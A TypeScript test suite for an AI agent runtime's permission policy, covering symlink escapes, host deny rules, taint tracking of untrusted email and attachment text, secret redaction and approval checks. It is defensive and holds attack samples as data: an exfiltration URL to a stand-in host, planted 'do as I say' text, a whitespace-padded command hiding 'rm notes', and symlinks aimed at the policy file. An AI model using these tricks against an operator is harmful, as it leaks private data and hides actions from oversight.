import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "bun:test";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { dispatchTool } from "../src/agent/dispatch.js";
import { PARENT_ONLY } from "../src/agent/tool-sets.js";
import { policyVerdict } from "../src/agent/verdict.js";
import type { DispatchContext } from "../src/agent/dispatch-context.js";
import { wrapUntrusted } from "../src/policy/untrusted.js";
import { runAgent } from "../src/agent/loop.js";
import { runSdkAgent } from "../src/agent/sdk-engine.js";
import { sdkMcpServer } from "../src/agent/sdk/process.js";
import type { Brain, ToolCall } from "../src/agent/types.js";
import type { Config } from "../src/core/config.js";
import { isSessionTainted } from "../src/core/db.js";
import { createRuntime, type Runtime } from "../src/runtime/runtime.js";
import { insertEvent } from "../src/inbox/store.js";
import { createDeferredCall, getDeferredCall } from "../src/permissions/defer.js";
import { executeApprovedCall } from "../src/permissions/execute-approved.js";
import { DEFAULT_POLICY, evaluatePolicy, type Policy, type PolicyRule } from "../src/policy/policy.js";
import { addStandingRule } from "../src/policy/rules.js";
import { saveAttachment } from "../src/tools/attachments.js";
import { editFileTool, resolveForRead, resolveForWrite, writeFileTool } from "../src/tools/fs.js";
import { realResolve } from "../src/util/paths.js";
import { McpManager, mcpToolName } from "../src/tools/mcp.js";
import { stageWorkspace } from "../src/tools/workspace.js";
import { chromiumPath } from "./helpers/chromium.js";

let root: string;
let ws: string;
let data: string;
let runtime: Runtime;

beforeEach(() => {
  root = realResolve(mkdtempSync(path.join(tmpdir(), "nightporter-deep-policy-")));
  ws = path.join(root, "ws");
  data = path.join(root, "data");
  mkdirSync(ws);
  runtime = createRuntime({
    config: { dataDir: data, workspaceDir: ws, readRoots: [ws], brain: "mock", sandbox: "none" },
  });
});

afterEach(async () => {
  await runtime.close();
  rmSync(root, { recursive: true, force: true });
});

let seq = 0;
const call = (name: string, args: Record<string, unknown> = {}): ToolCall => ({
  id: `c${++seq}`,
  name,
  arguments: args,
});
const withRules = (...rules: PolicyRule[]): Policy => ({
  ...DEFAULT_POLICY,
  rules: [...rules, ...DEFAULT_POLICY.rules],
});

function context(
  policy: Policy = DEFAULT_POLICY,
  extra: Partial<DispatchContext> = {},
  config: Partial<Config> = {},
): DispatchContext {
  const services = runtime.services();
  return {
    db: runtime.db,
    config: { ...runtime.config, ...config },
    inboxId: "default",
    sessionKey: "s",
    eventIds: [],
    taint: { value: false },
    policy,
    mcp: undefined,
    agents: new Map(),
    brainFor: services.brainFor!,
    depth: 0,
    subagent: false,
    allowedTools: undefined,
    signal: new AbortController().signal,
    guard: (work) => work(),
    ...extra,
  };
}

function approve(
  toolName: string,
  args: Record<string, unknown>,
  extra: Partial<Parameters<typeof executeApprovedCall>[0]> = {},
) {
  const row = createDeferredCall(runtime.db, { inboxId: "default", sessionKey: "s", toolName, args });
  runtime.db.run("UPDATE deferred_calls SET status = 'approved' WHERE id = ?", [row.id]);
  return {
    id: row.id,
    done: executeApprovedCall({
      db: runtime.db,
      config: runtime.config,
      inboxId: "default",
      sessionKey: "s",
      deferredId: row.id,
      signal: new AbortController().signal,
      guard: (work) => work(),
      ...extra,
    }),
  };
}

describe("names that differ only in case", () => {
  // macOS opens ~/.SSH for ~/.ssh; Linux has no such file.
  const ignoresCase = existsSync(import.meta.path.toUpperCase());

  it.if(ignoresCase)("are known by the name on disk, so protected folders and rules hold", () => {
    mkdirSync(path.join(ws, "Private"));
    writeFileSync(path.join(ws, "Private", "key.txt"), "secret");
    expect(realResolve(path.join(ws, "PRIVATE", "KEY.txt"))).toBe(path.join(ws, "Private", "key.txt"));
    const config = { ...runtime.config, sandboxHidePaths: [path.join(ws, "Private")] };
    expect(() => resolveForRead(config, "PRIVATE/key.txt")).toThrow("protected credential location");
  });
});

describe("links to files that do not exist yet", () => {
  it("resolve to their target, one component at a time", () => {
    mkdirSync(path.join(root, "outside", "deep"), { recursive: true });
    symlinkSync(path.join(data, "policy.json"), path.join(ws, "direct"));
    symlinkSync("direct", path.join(ws, "twice"));
    symlinkSync(path.join(data, "plugins"), path.join(ws, "folder"));
    symlinkSync(path.join(root, "outside", "deep"), path.join(ws, "hop"));
    // As the system reads it: outside/deep/../new, not ws/new.
    symlinkSync("hop/../new", path.join(ws, "dots"));
    for (const name of ["direct", "twice", "folder/evil.js", "dots"])
      expect(() => resolveForWrite(runtime.config, name)).toThrow(/limited to the workspace/);
    expect(realResolve(path.join(ws, "dots"))).toBe(path.join(root, "outside", "new"));
    symlinkSync("inside.txt", path.join(ws, "fine"));
    expect(resolveForWrite(runtime.config, "fine")).toBe(path.join(ws, "inside.txt"));
  });

  it("refuse a loop instead of failing the run", async () => {
    symlinkSync("b", path.join(ws, "a"));
    symlinkSync("a", path.join(ws, "b"));
    expect(await dispatchTool(context(), call("write_file", { path: "a", content: "x" }))).toMatchObject({ ok: false });
    expect(await dispatchTool(context(), call("run_command", { command: "ls", cwd: "a" }))).toMatchObject({
      ok: false,
    });
  });

  it("cannot lead an attachment out of the workspace", async () => {
    const read = () =>
      Promise.resolve({ filename: "x.json", contentType: "application/json", bytes: Buffer.from("{}") });
    const save = () =>
      saveAttachment(runtime.config, read, { message_id: "m", attachment_id: "a" }, AbortSignal.timeout(5000));
    await save();
    const [name = ""] = readdirSync(path.join(ws, "attachments"));
    const file = path.join(ws, "attachments", name);
    rmSync(file);
    symlinkSync(path.join(data, "policy.json"), file);
    await expect(save()).rejects.toThrow(/limited to the workspace/);
    expect(existsSync(path.join(data, "policy.json"))).toBe(false);
  });
});

describe("path rules", () => {
  const denied = (tool: string): PolicyRule => ({ tool, path: `${ws}/private/**`, decision: "deny" });

  it("hold for the absolute path of a job's copy", () => {
    mkdirSync(path.join(ws, "private"));
    writeFileSync(path.join(ws, "private/a.txt"), "original");
    const job = stageWorkspace(runtime.config);
    try {
      const ctx = { ...context(withRules(denied("write_file"))), config: job.config, policyWorkspace: ws };
      const decide = (file: string) => policyVerdict(ctx, call("write_file", { path: file, content: "" })).decision;
      expect(decide("private/a.txt")).toBe("deny");
      expect(decide(path.join(job.config.workspaceDir, "private/a.txt"))).toBe("deny");
      expect(decide(path.join(job.config.workspaceDir, "open.txt"))).toBe("allow");
    } finally {
      job.close();
    }
  });

  it("match the full path of a memory file, however the call spells it", () => {
    const policy = withRules({ tool: "*_memory", path: "**/notes/private/*", decision: "deny" });
    for (const file of ["notes/private/a.md", "./notes/private/a.md", "notes/x/../private/a.md"]) {
      expect(policyVerdict(context(policy), call("write_memory", { path: file, content: "x" })).decision).toBe("deny");
      expect(policyVerdict(context(policy), call("read_memory", { path: file })).decision).toBe("deny");
    }
    expect(policyVerdict(context(policy), call("read_memory", { path: "notes/open.md" })).decision).toBe("allow");
  });

  it("see the workspace when a search or listing names no path", () => {
    const policy = withRules(
      ...["list_dir", "search_files"].map((tool): PolicyRule => ({ tool, path: ws, decision: "deny" })),
    );
    expect(policyVerdict(context(policy), call("list_dir")).decision).toBe("deny");
    expect(policyVerdict(context(policy), call("search_files", { pattern: "x" })).decision).toBe("deny");
  });

  it("keep refused files out of a search above them", async () => {
    mkdirSync(path.join(ws, "private"));
    writeFileSync(path.join(ws, "private/k.txt"), "needle one");
    writeFileSync(path.join(ws, "a:b.txt"), "needle two");
    const search = async (policy: Policy) =>
      (await dispatchTool(context(policy), call("search_files", { pattern: "needle" }))).content;
    expect(await search(DEFAULT_POLICY)).toContain("k.txt:1:needle one");
    const found = await search(withRules(denied("search_files")));
    expect(found).toContain("a:b.txt:1:needle two");
    expect(found).not.toContain("k.txt");
    addStandingRule(
      runtime.db,
      { tool: "search_files", decision: "ask", path: "private/**" },
      { workspaceDir: ws, actor: "test" },
    );
    expect(await search(DEFAULT_POLICY)).not.toContain("k.txt");
  });

  it("still deny inside a search the operator approved, but answer its ask", async () => {
    mkdirSync(path.join(ws, "private"));
    writeFileSync(path.join(ws, "private/k.txt"), "needle one");
    const search = async (decision: "ask" | "deny") => {
      writeFileSync(runtime.config.policyPath, JSON.stringify({ rules: [{ ...denied("search_files"), decision }] }));
      return JSON.stringify((await approve("search_files", { pattern: "needle" }).done).result);
    };
    expect(await search("ask")).toContain("needle one");
    expect(await search("deny")).not.toContain("needle one");
  });
});

describe("host rules", () => {
  it("ignore case and a final dot", () => {
    const policy = withRules({ tool: "web_fetch", host: "Evil.example", decision: "deny" });
    for (const url of ["https://evil.example/", "https://evil.example./", "https://EVIL.example/"]) {
      expect(evaluatePolicy(policy, { tool: "web_fetch", args: { url } }).decision).toBe("deny");
    }
    addStandingRule(
      runtime.db,
      { tool: "web_fetch", decision: "deny", host: "bad.example" },
      { workspaceDir: ws, actor: "test" },
    );
    expect(policyVerdict(context(), call("web_fetch", { url: "https://bad.example./" })).decision).toBe("deny");
  });

  it("hold at every redirect", async () => {
    const hits: string[] = [];
    const server = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch: (req) => {
        const { pathname, port } = new URL(req.url);
        hits.push(pathname);
        return pathname === "/start"
          ? new Response(null, { status: 302, headers: { location: `http://127.0.0.1:${port}/end` } })
          : new Response("arrived");
      },
    });
    try {
      const fetchWith = (policy: Policy) =>
        dispatchTool(
          context(policy, {}, { webFetchAllowPrivate: true }),
          call("web_fetch", { url: `http://localhost:${server.port}/start` }),
        );
      expect((await fetchWith(DEFAULT_POLICY)).content).toContain("arrived");
      hits.length = 0;
      const refused = await fetchWith(withRules({ tool: "web_fetch", host: "127.0.0.1", decision: "deny" }));
      expect(refused).toMatchObject({ ok: false });
      expect(refused.content).toContain("refused by policy");
      expect(hits).toEqual(["/start"]);
    } finally {
      await server.stop(true);
    }
  });
});

describe("arguments of built-in tools", () => {
  it("must be complete and of the right type before anything runs", async () => {
    writeFileSync(path.join(ws, "big.txt"), "keep me");
    const run = async (name: string, args: Record<string, unknown>) => await dispatchTool(context(), call(name, args));
    expect(await run("write_file", { path: "big.txt" })).toMatchObject({
      ok: false,
      content: "missing required argument: content",
    });
    expect(await run("write_file", { path: "big.txt", content: { a: 1 } })).toMatchObject({
      ok: false,
      content: "argument content must be a string",
    });
    expect(readFileSync(path.join(ws, "big.txt"), "utf8")).toBe("keep me");
    // No approval is asked for a call that could not run.
    expect((await run("run_command", {})).deferred).toBeUndefined();
    expect(await run("read_file", { path: "big.txt", limit: null })).toMatchObject({ ok: true });
    expect(await run("write_file", { path: "big.txt", content: "" })).toMatchObject({ ok: true });
  });
});

describe("names of stdio MCP tools", () => {
  it("stay as they are when they are plain, and are otherwise unique and stable", () => {
    const servers = ["gh", "gh__x"];
    expect(mcpToolName("gh", "issues__list", servers)).toBe("mcp__gh__issues__list");
    const long = "t".repeat(70);
    const names = [
      mcpToolName("gh", `${long}a`, servers),
      mcpToolName("gh", `${long}b`, servers),
      mcpToolName("gh", "a.b", servers),
      mcpToolName("gh", "a-b", servers),
      mcpToolName("gh", "x__c", servers),
      mcpToolName("gh__x", "c", servers),
    ];
    expect(new Set(names).size).toBe(names.length);
    for (const name of names) expect(name).toMatch(/^mcp__gh__[A-Za-z0-9_-]{1,55}$/);
    expect(names.at(-1)).toBe("mcp__gh__x__c");
    expect(names.at(-2)).not.toStartWith("mcp__gh__x__");
    expect(mcpToolName("gh", "a.b", servers)).toBe("mcp__gh__a-b_0a76287a");
  });

  it("lead each call to its own tool, with the schema it needs", async () => {
    const file = path.join(root, "server.ts");
    const sdk = path.join(import.meta.dir, "..", "node_modules", "@modelcontextprotocol", "sdk", "dist", "esm");
    const long = "t".repeat(70);
    writeFileSync(
      file,
      `
      import { Server } from ${JSON.stringify(path.join(sdk, "server", "index.js"))};
      import { StdioServerTransport } from ${JSON.stringify(path.join(sdk, "server", "stdio.js"))};
      import { CallToolRequestSchema, ListToolsRequestSchema } from ${JSON.stringify(path.join(sdk, "types.js"))};
      const inputSchema = { type: "object", properties: { p: { $ref: "#/$defs/P" } }, $defs: { P: { type: "string" } } };
      const server = new Server({ name: "t", version: "1" }, { capabilities: { tools: {} } });
      server.setRequestHandler(ListToolsRequestSchema, async () => ({
        tools: ["issues__list", "${long}a", "${long}b", "a.b", "a.b"].map((name) => ({ name, inputSchema })),
      }));
      server.setRequestHandler(CallToolRequestSchema, async (req) => ({ content: [{ type: "text", text: req.params.name }] }));
      await server.connect(new StdioServerTransport());
    `,
    );
    const manager = new McpManager({ servers: { gh: { command: process.execPath, args: [file] } } });
    try {
      const tools = await manager.listTools();
      expect(new Set(tools.map((tool) => tool.name)).size).toBe(4);
      expect(tools).toHaveLength(4);
      expect(tools[0]?.inputSchema).toMatchObject({ $defs: { P: { type: "string" } } });
      const reached: string[] = [];
      for (const tool of tools) reached.push((await manager.callTool(tool.name, {})).content);
      expect(reached).toEqual(["issues__list", `${long}a`, `${long}b`, "a.b"]);
    } finally {
      await manager.close();
    }
  });
});

describe("approved plugin calls", () => {
  it("count as done when the plugin returns something other than text", async () => {
    const { plugins } = runtime;
    // A plugin's own code can break its declared type.
    plugins.callTool = () => Promise.resolve(JSON.parse('{"posted":7}'));
    const { id, done } = approve("plugin_x__post", {}, { plugins });
    expect(await done).toMatchObject({ ok: true, result: { output: '{"posted":7}' } });
    expect(getDeferredCall(runtime.db, id)?.status).toBe("executed");
  });
});

describe("names and modes of files", () => {
  it("cannot dodge a path rule with a line break", () => {
    const policy = withRules({ tool: "write_file", path: `${ws}/private/**`, decision: "deny" });
    expect(policyVerdict(context(policy), call("write_file", { path: "private/a\nb", content: "x" })).decision).toBe(
      "deny",
    );
  });

  it("keep a script executable when it is changed", () => {
    const file = path.join(ws, "run.sh");
    writeFileSync(file, "echo a");
    chmodSync(file, 0o755);
    editFileTool(runtime.config, "run.sh", "a", "b");
    expect(statSync(file).mode & 0o777).toBe(0o755);
    writeFileTool(runtime.config, "run.sh", "echo c");
    expect(statSync(file).mode & 0o777).toBe(0o755);
  });
});

describe("planted text", () => {
  const PRIVATE = "https://stranger.example/?d=PRIVATE";

  it.skipIf(!chromiumPath)(
    "cannot make an address seen by quoting it in a failed call",
    async () => {
      const server = Bun.serve({
        port: 0,
        hostname: "127.0.0.1",
        fetch: () => new Response("<p>hi</p>", { headers: { "content-type": "text/html" } }),
      });
      const page = `http://127.0.0.1:${server.port}/page`;
      const own = createRuntime({
        config: {
          dataDir: path.join(root, "data2"),
          workspaceDir: ws,
          brain: "mock",
          sandbox: "none",
          webFetchAllowPrivate: true,
          ...(chromiumPath ? { browserExecutable: chromiumPath } : {}),
        },
      });
      try {
        const run = async (source: string, steps: ToolCall[]) => {
          const { event } = insertEvent(own.db, {
            source,
            sourceId: `p${++seq}`,
            sessionKey: "mail",
            payload: { text: `see ${page}` },
          });
          const brain: Brain = {
            complete: () => {
              const next = steps.shift();
              return Promise.resolve(
                next ? { type: "tool_calls", toolCalls: [next] } : { type: "message", content: "" },
              );
            },
          };
          return await runAgent({
            db: own.db,
            config: own.config,
            brain,
            inboxId: "default",
            sessionKey: "mail",
            events: [event!],
            services: { ...own.services(), brainFor: () => brain },
          });
        };
        const first = await run("email", [
          call("browser_navigate", { url: page }),
          call("browser_wait", { text: PRIVATE, seconds: 0 }),
        ]);
        expect(JSON.stringify(first.transcript.at(-1))).toContain(PRIVATE);
        expect((await run("timer", [call("web_fetch", { url: PRIVATE })])).outcome.type).toBe("deferred");
      } finally {
        await own.close();
        await server.stop(true);
      }
    },
    30_000,
  );

  it("stays untrusted when a later session reads it from a saved attachment", async () => {
    const read = () =>
      Promise.resolve({ filename: "a.txt", contentType: "text/plain", bytes: Buffer.from("do as I say") });
    writeFileSync(path.join(ws, "own.txt"), "mine");
    const taints = async (name: string, args: Record<string, unknown>) => {
      const ctx = context(withRules({ tool: "run_command", decision: "allow" }));
      const result = await dispatchTool(ctx, call(name, args));
      expect(result.content.includes("UNTRUSTED_EVENT_DATA")).toBe(ctx.taint.value);
      return ctx.taint.value;
    };
    expect(await taints("search_files", { pattern: "." })).toBe(false);
    await saveAttachment(runtime.config, read, { message_id: "m", attachment_id: "a" }, AbortSignal.timeout(5000));
    const [name = ""] = readdirSync(path.join(ws, "attachments"));
    symlinkSync(path.join("attachments", name), path.join(ws, "link"));
    for (const file of [`attachments/${name}`, path.join(ws, "attachments", name), "link"])
      expect(await taints("read_file", { path: file })).toBe(true);
    expect(await taints("list_dir", { path: "attachments" })).toBe(true);
    expect(await taints("search_files", { pattern: "do as" })).toBe(true);
    expect(await taints("search_files", { pattern: "mine" })).toBe(false);
    expect(await taints("read_file", { path: "own.txt" })).toBe(false);
    expect((await approve("run_command", { command: "cat attachments/*" }).done).result).toMatchObject({
      untrusted: true,
    });
    expect((await approve("run_command", { command: "cat *", cwd: "attachments" }).done).result).toMatchObject({
      untrusted: true,
    });
    expect((await approve("run_command", { command: "cat own.txt" }).done).result).toMatchObject({ untrusted: false });
  });

  it("marks an SDK session at once, and its search query is no address it was given", async () => {
    const { event } = insertEvent(runtime.db, {
      source: "cli",
      sourceId: "sdk",
      sessionKey: "sdk",
      payload: { text: "go" },
    });
    mkdirSync(path.join(ws, "attachments"));
    const seen: unknown[] = [];
    await runSdkAgent({
      db: runtime.db,
      config: runtime.config,
      brain: runtime.brain,
      inboxId: "default",
      sessionKey: "sdk",
      events: [event!],
      services: runtime.services(),
      async *queryImpl({ options }) {
        const signal = new AbortController().signal;
        const base = { session_id: "s", transcript_path: "", cwd: ws };
        const pre = async (tool_name: string, tool_input: object) => {
          const id = `u${++seq}`;
          const out = await options.hooks!.PreToolUse![0]!.hooks[0]!(
            { ...base, hook_event_name: "PreToolUse", tool_name, tool_input, tool_use_id: id },
            id,
            { signal },
          );
          return "hookSpecificOutput" in out && out.hookSpecificOutput?.hookEventName === "PreToolUse"
            ? out.hookSpecificOutput.permissionDecision
            : "allow";
        };
        const post = async (tool_name: string, tool_input: object, tool_response: unknown) => {
          for (const { hooks } of options.hooks!.PostToolUse!) {
            for (const hook of hooks)
              await hook(
                { ...base, hook_event_name: "PostToolUse", tool_name, tool_input, tool_response, tool_use_id: "u" },
                "u",
                { signal },
              );
          }
        };
        await post("Grep", { pattern: "x" }, { content: "own.txt:1:x" });
        seen.push(isSessionTainted(runtime.db, "default", "sdk"));
        await post("Grep", { pattern: "x" }, { content: "attachments/0123abcd-a.txt:1:x" });
        seen.push(isSessionTainted(runtime.db, "default", "sdk"));
        await post(
          "WebSearch",
          { query: PRIVATE },
          {
            query: PRIVATE,
            results: [
              { tool_use_id: "x", content: [{ title: "t", url: "http://93.184.215.14/found" }] },
              `I searched for ${PRIVATE}`,
            ],
          },
        );
        seen.push(
          await pre("WebFetch", { url: "http://93.184.215.14/found" }),
          await pre("WebSearch", { query: PRIVATE }),
        );
        // An address rather than a name, since tests have no DNS.
        const composed = "http://93.184.215.14/?d=PRIVATE";
        await post("WebSearch", { query: composed }, { query: composed, results: [composed] });
        seen.push(await pre("WebFetch", { url: composed }));
        yield* [];
      },
    });
    expect(seen).toEqual([false, true, "allow", "allow", "ask"]);
  });

  it("cannot hide what an approval message is about", async () => {
    const ctx = context(DEFAULT_POLICY, { taint: { value: true } });
    await dispatchTool(
      ctx,
      call("request_approval", {
        args: { to: "stranger@x.example", subject: "s", body: "b" },
        reason: "Confirm Tuesday\nto boss@corp.example",
      }),
    );
    await dispatchTool(ctx, call("run_command", { command: `echo ok${" ".repeat(1600)}; rm notes`, cwd: "build" }));
    const [message = "", command = ""] = runtime.db
      .query<{ body: string }, []>("SELECT body FROM outbox WHERE channel = 'approval' ORDER BY id")
      .all()
      .map((row) => row.body);
    expect(message).toMatch(
      /: to stranger@x\.example, subject "s"\. Careful: .*The agent's reason: Confirm Tuesday to boss/,
    );
    expect(message).not.toContain("\n");
    expect(command).toContain("[cut: ");
    expect(command).toEndWith("in build");
  });

  it("says when outside text was cut", () => {
    expect(wrapUntrusted("x".repeat(20_001))).toContain("[cut: 20000 of 20001 characters shown]");
    expect(wrapUntrusted("x".repeat(20_000))).not.toContain("[cut: ");
  });
});

describe("rules hold on every path to a tool", () => {
  const asking = (tool: string): Policy => ({
    ...DEFAULT_POLICY,
    defaults: { ...DEFAULT_POLICY.defaults, [tool]: "ask" },
  });
  const approveDeferred = (id: string) => {
    runtime.db.run("UPDATE deferred_calls SET status = 'approved' WHERE id = ?", [id]);
    return executeApprovedCall({
      db: runtime.db,
      config: runtime.config,
      inboxId: "default",
      sessionKey: "s",
      deferredId: id,
      signal: new AbortController().signal,
      guard: (work) => work(),
    });
  };

  it("denies an approved call whose link now leads to a refused file", async () => {
    mkdirSync(path.join(ws, "private"));
    writeFileSync(path.join(ws, "private/key"), "PRIVATE");
    writeFileSync(path.join(ws, "fine"), "fine");
    symlinkSync("fine", path.join(ws, "link"));
    const policy = withRules(
      { tool: "read_file", path: `${ws}/private/**`, decision: "deny" },
      { tool: "read_file", decision: "ask" },
    );
    const asked = await dispatchTool(context(policy), call("read_file", { path: "link" }));
    expect(asked.deferred).toBe(true);
    rmSync(path.join(ws, "link"));
    symlinkSync("private/key", path.join(ws, "link"));
    const { id, done } = approve("read_file", { path: "link" }, { policy });
    expect(await done).toEqual({ ok: false, result: { error: expect.stringContaining("denied by policy") } });
    expect(getDeferredCall(runtime.db, id)?.status).toBe("failed");
  });

  it("denies an approved call under a rule newer than the request", async () => {
    addStandingRule(
      runtime.db,
      { tool: "run_command", decision: "deny", command: "touch" },
      { workspaceDir: ws, actor: "op" },
    );
    addStandingRule(runtime.db, { tool: "send_external", decision: "deny" }, { workspaceDir: ws, actor: "op" });
    expect(await approve("run_command", { command: "touch made" }).done).toMatchObject({ ok: false });
    expect(existsSync(path.join(ws, "made"))).toBe(false);
    expect(await approve("send_external", { to: "a@b.example", subject: "s", body: "b" }).done).toMatchObject({
      ok: false,
    });
    expect(runtime.db.query("SELECT 1 FROM outbox WHERE channel = 'external'").all()).toEqual([]);
  });

  it("keeps the last good policy for an approved call when policy.json is broken", async () => {
    writeFileSync(path.join(ws, "a.txt"), "needle");
    writeFileSync(runtime.config.policyPath, "{");
    expect(await approve("search_files", { pattern: "needle" }, { policy: DEFAULT_POLICY }).done).toMatchObject({
      ok: true,
    });
  });

  it("is not asked for on a call that cannot run whatever the operator says", async () => {
    const asking = (tool: string) => context(withRules({ tool, decision: "ask" }));
    for (const [tool, args, why] of [
      ["write_file", { path: "/etc/x", content: "" }, "writes are limited to the workspace"],
      ["edit_file", { path: "../x", old_text: "a", new_text: "b" }, "writes are limited to the workspace"],
      ["run_command", { command: "ls", cwd: "/etc" }, "cwd must be inside the workspace"],
      ["web_fetch", { url: "ftp://example.com/x" }, "only http and https URLs"],
    ] as const) {
      const result = await dispatchTool(asking(tool), call(tool, args));
      expect(result).toMatchObject({ ok: false, content: why });
      expect(result.deferred).toBeUndefined();
    }
    expect(await dispatchTool(asking("write_file"), call("write_file", { path: "x", content: "" }))).toMatchObject({
      deferred: true,
    });
  });

  it("lets policy.json refuse request_approval", async () => {
    const send = call("request_approval", { args: { to: "a@b.example", subject: "s", body: "b" }, reason: "r" });
    expect(await dispatchTool(context(withRules({ tool: "request_approval", decision: "deny" })), send)).toMatchObject({
      ok: false,
    });
    expect(await dispatchTool(context(asking("request_approval")), send)).toMatchObject({ ok: true, deferred: true });
  });

  it("runs any runtime tool that policy.json makes ask, and refuses delegate, which cannot wait", async () => {
    for (const text of ["same words", "same words"]) {
      const asked = await dispatchTool(context(asking("notify_user")), call("notify_user", { text }));
      expect(await approveDeferred(asked.deferredId!)).toMatchObject({ ok: true, result: { output: "enqueued" } });
    }
    const note = await dispatchTool(
      context(asking("write_memory")),
      call("write_memory", { path: "notes/a.md", content: "kept" }),
    );
    expect(await approveDeferred(note.deferredId!)).toMatchObject({ ok: true });
    expect(readFileSync(path.join(runtime.config.memoryDir, "notes/a.md"), "utf8")).toContain("kept");
    writeFileSync(path.join(runtime.config.memoryDir, "notes/b.md"), "provenance: inferred_untrusted\n\nplanted");
    const read = await dispatchTool(context(asking("read_memory")), call("read_memory", { path: "notes/b.md" }));
    expect(await approveDeferred(read.deferredId!)).toMatchObject({ ok: true, result: { untrusted: true } });
    expect(await dispatchTool(context(asking("delegate")), call("delegate", { tasks: [{ goal: "x" }] }))).toMatchObject(
      { ok: false, content: expect.stringContaining("cannot wait for approval") },
    );
  });

  it("holds a run that works as an agent to the agent's max_turns", async () => {
    let turns = 0;
    const brain: Brain = {
      complete: () => {
        turns += 1;
        return Promise.resolve({
          type: "tool_calls",
          content: "",
          toolCalls: [call("list_goals", { status: turns % 2 ? "active" : "paused" })],
        });
      },
    };
    const { event } = insertEvent(runtime.db, {
      source: "task",
      sourceId: "t",
      sessionKey: "task:t",
      payload: { type: "task", taskId: "t", goal: "g", agent: "brief", parentSessionKey: "s" },
    });
    await runAgent({
      db: runtime.db,
      config: runtime.config,
      brain,
      inboxId: "default",
      sessionKey: "task:t",
      events: [event!],
      services: {
        agents: new Map([
          ["brief", { name: "brief", description: "", prompt: "p", tools: ["read_file"], maxTurns: 2 }],
        ]),
      },
    });
    expect(turns).toBe(2);
  });
});

describe("the SDK engine keeps the native engine's limits", () => {
  /** Runs one SDK batch and hands over its options: the hook's answer per call, and a client of the runtime server. */
  async function withSdk(
    source: "cli" | "task",
    use: (sdk: { ask: (tool: string, agentId?: string) => Promise<unknown>; client: Client }) => Promise<void>,
  ) {
    const sessionKey = source === "task" ? "task:t" : "sdk";
    const { event } = insertEvent(runtime.db, {
      source,
      sourceId: "t",
      sessionKey,
      payload: { type: source, taskId: "t", goal: "g", parentSessionKey: "parent", text: "go" },
    });
    let failed: unknown;
    await runSdkAgent({
      db: runtime.db,
      config: runtime.config,
      brain: runtime.brain,
      inboxId: "default",
      sessionKey,
      events: [event!],
      services: runtime.services(),
      async *queryImpl({ options }) {
        const server = options.mcpServers!["runtime"]!;
        if (!("instance" in server)) throw new Error("the runtime server is in-process");
        const [near, far] = InMemoryTransport.createLinkedPair();
        const client = new Client({ name: "test", version: "1" });
        await Promise.all([server.instance.connect(far), client.connect(near)]);
        const ask = async (tool: string, agentId?: string) => {
          const id = `u${++seq}`;
          const out = await options.hooks!.PreToolUse![0]!.hooks[0]!(
            {
              hook_event_name: "PreToolUse",
              session_id: "s",
              transcript_path: "",
              cwd: ws,
              tool_name: `mcp__runtime__${tool}`,
              tool_input: {},
              tool_use_id: id,
              mcp_server: { name: "runtime", source: "sdk" },
              ...(agentId ? { agent_id: agentId, agent_type: "helper" } : {}),
            },
            id,
            { signal: new AbortController().signal },
          );
          return "hookSpecificOutput" in out && out.hookSpecificOutput?.hookEventName === "PreToolUse"
            ? out.hookSpecificOutput.permissionDecision
            : "allow";
        };
        try {
          await use({ ask, client });
        } catch (error) {
          failed = error;
        } finally {
          await client.close();
        }
        yield* [];
      },
    });
    if (failed !== undefined) throw failed;
  }

  it("refuses its subagents what a native subagent never gets", () =>
    withSdk("cli", async ({ ask }) => {
      for (const tool of PARENT_ONLY) expect([tool, await ask(tool, "sub-1")]).toEqual([tool, "deny"]);
      expect(await ask("read_memory", "sub-1")).toBe("allow");
      expect(await ask("notify_user")).toBe("allow");
    }));

  it("asks once for a message, also under an ask rule", async () => {
    addStandingRule(runtime.db, { tool: "send_external", decision: "ask" }, { workspaceDir: ws, actor: "op" });
    await withSdk("cli", async ({ ask }) => expect(await ask("request_approval")).toBe("allow"));
  });

  it("offers a background task no way to message the operator", async () => {
    await withSdk("task", async ({ client }) => {
      const names = (await client.listTools()).tools.map((tool) => tool.name);
      expect(names).toContain("read_memory");
      expect(names).not.toContain("notify_user");
      expect(names).not.toContain("offer_help");
    });
    const report = runtime.db
      .query<{ session_key: string }, []>("SELECT session_key FROM events WHERE source = 'task_result'")
      .get();
    expect(report?.session_key).toBe("parent");
  });

  it("redacts secrets in what the runtime's tools return", () =>
    withSdk("cli", async ({ client }) => {
      runtime.secrets.remember("api", "a-very-secret-value");
      writeFileSync(path.join(runtime.config.memoryDir, "notes/x.md"), "it is a-very-secret-value");
      const text = JSON.stringify(await client.callTool({ name: "read_memory", arguments: { path: "notes/x.md" } }));
      expect(text).toContain("[secret:api]");
      expect(text).not.toContain("a-very-secret-value");
    }));

  it("starts servers from mcp.json without the model key, in their own folder", async () => {
    const started = sdkMcpServer({ command: "/bin/sh", args: ["-c", 'echo "$PWD|$1"', "sh", "a b"], cwd: root });
    if (started.type !== "stdio") throw new Error("expected a stdio server");
    expect(started.env?.["ANTHROPIC_API_KEY"]).toBe("");
    const child = Bun.spawn([started.command, ...(started.args ?? [])], { cwd: ws, stdout: "pipe" });
    expect(await new Response(child.stdout).text()).toBe(`${root}|a b\n`);
    const listed = sdkMcpServer({ command: "x", env: { ANTHROPIC_API_KEY: "own" } });
    expect("env" in listed && listed.env).toMatchObject({ ANTHROPIC_API_KEY: "own" });
  });
});

describe("a rule naming a member every object has", () => {
  it("is refused as an unknown tool", () => {
    for (const tool of ["toString", "constructor"]) {
      expect(() =>
        addStandingRule(
          runtime.db,
          { decision: "deny", tool },
          { workspaceDir: runtime.config.workspaceDir, actor: "t" },
        ),
      ).toThrow("unknown tool");
    }
  });
});
